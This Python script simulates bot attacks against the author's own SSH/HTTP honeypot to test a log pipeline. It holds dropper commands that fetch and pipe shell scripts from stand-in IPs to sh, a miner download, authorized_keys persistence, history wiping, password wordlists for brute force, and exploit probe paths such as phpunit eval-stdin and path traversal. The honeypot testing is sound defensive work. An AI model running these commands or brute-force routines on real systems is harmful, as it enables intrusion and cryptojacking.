# fake attack traffic, to test the whole pipeline (honeypot -> alloy -> loki -> grafana)
# before putting the box on the internet. replays the kind of sessions real bots run.
#
#   python tools/simulate.py honeypot 2222 8080 [rounds]
import asyncio
import random
import sys

import asyncssh

USERS = ["root", "admin", "ubuntu", "test", "oracle", "pi", "user", "postgres", "git", "deploy"]
PASSWORDS = ["123456", "password", "admin", "root", "12345678", "qwerty", "1q2w3e4r", "P@ssw0rd",
             "toor", "raspberry", "admin123", "letmein", "changeme", "abc123", "111111", "welcome"]

SCRIPTS = {
    "recon": ["uname -a", "nproc", "cat /proc/cpuinfo", "free -m", "whoami"],
    "dropper": ["cd /tmp", "wget http://198.51.100.23/bins/x86.sh", "chmod +x x86.sh", "sh x86.sh", "rm -rf x86.sh"],
    "dropper2": ["cd /tmp || cd /var/run", "curl -s http://203.0.113.77/i.sh | sh", "history -c"],
    "miner": ["nproc", "cd /tmp", "wget http://198.51.100.9/xmrig.tar.gz", "./xmrig -o stratum+tcp://pool.example:3333 -B"],
    "persistence": ["mkdir -p ~/.ssh", "echo ssh-rsa AAAAB3NzaC1yc2E... >> ~/.ssh/authorized_keys", "chattr +i ~/.ssh/authorized_keys"],
}

PATHS = ["/wp-login.php", "/xmlrpc.php", "/.env", "/.git/config", "/phpmyadmin/", "/admin", "/",
         "/cgi-bin/../../../../bin/sh", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/.aws/credentials"]


async def ssh_try(host, port, user, pw, cmds=None):
    try:
        async with asyncssh.connect(host, port=port, username=user, password=pw, known_hosts=None,
                                    login_timeout=10, client_keys=None) as conn:
            for c in cmds or []:
                await conn.run(c, check=False)
            return True
    except (asyncssh.PermissionDenied, asyncssh.DisconnectError, OSError):
        return False


async def bot(host, ssh_port, http_port):
    kind = random.choices(["scanner", "brute", "check", "recon", "dropper", "dropper2", "miner", "persistence", "web"],
                          weights=[10, 30, 6, 10, 7, 5, 4, 3, 25])[0]
    if kind == "scanner":
        r, w = await asyncio.open_connection(host, ssh_port)
        await r.readline()   # grab the banner and leave
        w.close()
    elif kind == "brute":
        user = random.choice(USERS)
        for pw in random.sample(PASSWORDS, random.randint(3, 8)):
            if pw in ("123456", "password", "admin", "root", "12345678", "qwerty", "toor", "raspberry", "admin123"):
                continue   # a pure brute force bot here only ever fails, the next kinds get in
            await ssh_try(host, ssh_port, user, pw)
    elif kind == "check":
        await ssh_try(host, ssh_port, "root", random.choice(["123456", "admin", "root"]))
    elif kind == "web":
        for p in random.sample(PATHS, random.randint(1, 4)):
            r, w = await asyncio.open_connection(host, http_port)
            w.write(f"GET {p} HTTP/1.1\r\nHost: x\r\nUser-Agent: Mozilla/5.0 zgrab/0.x\r\n\r\n".encode())
            await w.drain()
            await r.read()
            w.close()
    else:
        await ssh_try(host, ssh_port, random.choice(["root", "admin"]), "wrong-" + str(random.randint(1, 99)))
        await ssh_try(host, ssh_port, "root", random.choice(["123456", "root", "admin"]), SCRIPTS[kind])


async def main(host, ssh_port, http_port, rounds):
    for _ in range(rounds):
        await asyncio.gather(*(bot(host, ssh_port, http_port) for _ in range(random.randint(1, 4))), return_exceptions=True)
        await asyncio.sleep(random.uniform(0.5, 3))


if __name__ == "__main__":
    h, s, w = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
    asyncio.run(main(h, s, w, int(sys.argv[4]) if len(sys.argv) > 4 else 50))
